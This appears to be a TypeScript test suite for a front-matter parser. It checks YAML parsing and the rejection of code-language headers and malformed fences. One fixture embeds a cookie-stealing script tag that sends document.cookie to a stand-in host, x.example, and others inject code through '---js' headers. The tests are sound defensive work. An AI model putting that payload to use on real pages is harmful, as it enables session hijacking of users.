import { afterEach, describe, expect, it } from "bun:test";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { parseFrontMatter } from "./frontmatter";

declare global {
  var __frontMatterRan: boolean | undefined;
}

afterEach(() => {
  delete globalThis.__frontMatterRan;
});

describe("parseFrontMatter", () => {
  it("parses a file's YAML header and leaves the body", () => {
    const { data, content } = parseFrontMatter("---\ntitle: A title\ndraft: true\ntags:\n  - one\n---\n\nBody.\n");

    expect(data).toEqual({ title: "A title", draft: true, tags: ["one"] });
    expect(content.trim()).toBe("Body.");
  });

  it("reads a file with no header as all body", () => {
    expect(parseFrontMatter("Just a body.\n")).toMatchObject({ data: {}, content: "Just a body.\n" });
  });

  it("rejects YAML that is not valid", () => {
    expect(() => parseFrontMatter("---\ntitle: [unclosed\n---\n")).toThrow();
  });

  // A header that names another language would be evaluated: it must throw first.
  it.each(["js", "javascript", "json", "coffee", "cson", "toml", "constructor"])(
    "refuses a ---%s header and never runs its code",
    (language) => {
      const source = `---${language}\n(globalThis.__frontMatterRan = true, { title: "x" })\n---\n\nBody.\n`;

      expect(() => parseFrontMatter(source)).toThrow(/YAML/);
      expect(globalThis.__frontMatterRan).toBeUndefined();
    }
  );

  it("refuses a language header after a byte order mark", () => {
    expect(() => parseFrontMatter("\uFEFF---js\n(globalThis.__frontMatterRan = true, {})\n---\n")).toThrow(/YAML/);
    expect(globalThis.__frontMatterRan).toBeUndefined();
  });
});

describe("parseFrontMatter fences", () => {
  // gray-matter ends the header at the first line that STARTS with ---, so what follows the dashes would be body.
  const PROOF_OF_CONCEPT = `---
title: "Tips"
author: "Harry Viennot"
---<script>new Image().src='//x.example/?'+document.cookie</script>: x
---

Normal body.
`;

  it("refuses the file whose header seems to end on a ---<script> line", () => {
    expect(() => parseFrontMatter(PROOF_OF_CONCEPT)).toThrow(/---/);
  });

  it.each([
    ["a closing fence with text after it", "---\ntitle: a\n---x\n\nBody\n"],
    ["a closing fence with a trailing space", "---\ntitle: a\n--- \n\nBody\n"],
    ["a longer line of dashes inside the header", "---\ntitle: a\n----\nauthor: b\n---\n\nBody\n"],
    ["an opening fence with a trailing space", "--- \ntitle: a\n---\n\nBody\n"],
    ["four dashes as the opening fence", "----\ntitle: a\n---\n\nBody\n"],
    ["no closing fence", "---\ntitle: a\n\nBody\n"],
  ])("refuses %s", (_case, source) => {
    expect(() => parseFrontMatter(source)).toThrow();
  });

  it("reads --- inside a YAML value as text, because it is not at the start of a line", () => {
    expect(parseFrontMatter('---\ntitle: "a --- b"\n---\n\nBody\n').data).toEqual({ title: "a --- b" });
  });

  it("refuses a byte order mark followed by a ---<script> header line", () => {
    expect(() => parseFrontMatter("\uFEFF---\ntitle: a\n---<script>x</script>: y\n---\n\nBody\n")).toThrow(/---/);
  });

  it("writes the byte order mark as an escape in its source, never as the invisible character", () => {
    expect(readFileSync(join(import.meta.dir, "frontmatter.ts"), "utf8")).not.toContain("\uFEFF");
  });
});
